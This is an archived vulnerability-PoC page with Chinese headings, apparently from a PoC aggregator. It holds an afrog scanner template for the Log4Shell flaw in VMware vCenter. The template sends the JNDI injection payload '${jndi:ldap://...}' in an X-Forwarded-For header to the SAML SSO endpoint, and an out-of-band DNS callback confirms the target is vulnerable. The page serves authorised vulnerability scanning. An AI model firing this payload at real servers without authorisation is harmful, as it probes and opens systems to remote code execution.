---
title: 'vmware-vcenter-log4j-jndi-rce-temp: VMware VCenter - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: VMware VCenter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vmware-vcenter-log4j-jndi-rce-temp.yaml
biupoc_url: https://poc.biu.life/ti/aXIvm0H8jCKf-MJWhNxpsq1ldVDr6zagXEYZcmiYpnZvQetuwLk9jidIIDMFh6JXUbCWwZsX21Xlv8Pztka6uKtvOhI7bcrhW7aJ2QbgRyDhnKwGGhe64u2TExcEmbheU8e4Uzue-bTp
references:
- https://github.com/reewardius/log4shell-templates/blob/main/vmware-vcenter-log4j-jndi-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/vmware-vcenter-log4shell-rce
- https://kb.vmware.com/s/article/87081
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://community.broadcom.com/vmware-cloud-foundation/discussion/cve-2021-44228-apache-log4j-remote-code-execution-vulnerability
- https://www.rapid7.com/db/modules/exploit/multi/http/vmware_vcenter_log4shell/
- https://www.sprocketsecurity.com/blog/how-to-exploit-log4j-vulnerabilities-in-vmware-vcenter
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://blogs.vmware.com/security/2021/12/investigating-cve-2021-44228-log4shell-vulnerability.html
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
---

# vmware-vcenter-log4j-jndi-rce-temp: VMware VCenter - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aXIvm0H8jCKf-MJWhNxpsq1ldVDr6zagXEYZcmiYpnZvQetuwLk9jidIIDMFh6JXUbCWwZsX21Xlv8Pztka6uKtvOhI7bcrhW7aJ2QbgRyDhnKwGGhe64u2TExcEmbheU8e4Uzue-bTp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware VCenter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware VCenter is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: vmware-vcenter-log4j-jndi-rce-temp

info:
  name: VMware VCenter - Remote Code Execution (Apache Log4j)
  author: _0xf4n9x_
  severity: critical
  verifed: true
  description: |
    VMware VCenter is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://www.vmware.com/security/advisories/VMSA-2021-0028.html
    - https://github.com/advisories/GHSA-jfh8-c2jp-5v3q
    - https://twitter.com/tnpitsecurity/status/1469429810216771589
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  tags: cve,cve2021,rce,jndi,log4j,vcenter,vmware
  created: 2023/07/02

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /websso/SAML2/SSO/vsphere.local?SAMLRequest=
      headers:
        X-Forwarded-For: "${jndi:ldap://{{oobDNS}}}"
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_vmware-vcenter-log4j-jndi-rce-temp-vmware-vcenter-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_vmware-vcenter-log4j-jndi-rce-temp-vmware-vcenter-remote-code-execution-apache-log4j.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vmware-vcenter-log4j-jndi-rce-temp.yaml
- https://github.com/reewardius/log4shell-templates/blob/main/vmware-vcenter-log4j-jndi-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/vmware-vcenter-log4shell-rce
- https://kb.vmware.com/s/article/87081
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://community.broadcom.com/vmware-cloud-foundation/discussion/cve-2021-44228-apache-log4j-remote-code-execution-vulnerability
- https://www.rapid7.com/db/modules/exploit/multi/http/vmware_vcenter_log4shell/
- https://www.sprocketsecurity.com/blog/how-to-exploit-log4j-vulnerabilities-in-vmware-vcenter
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://blogs.vmware.com/security/2021/12/investigating-cve-2021-44228-log4shell-vulnerability.html
- https://knowledge.broadcom.com/external/article/317588/vmware-response-to-cve202144228-and-cve2.html
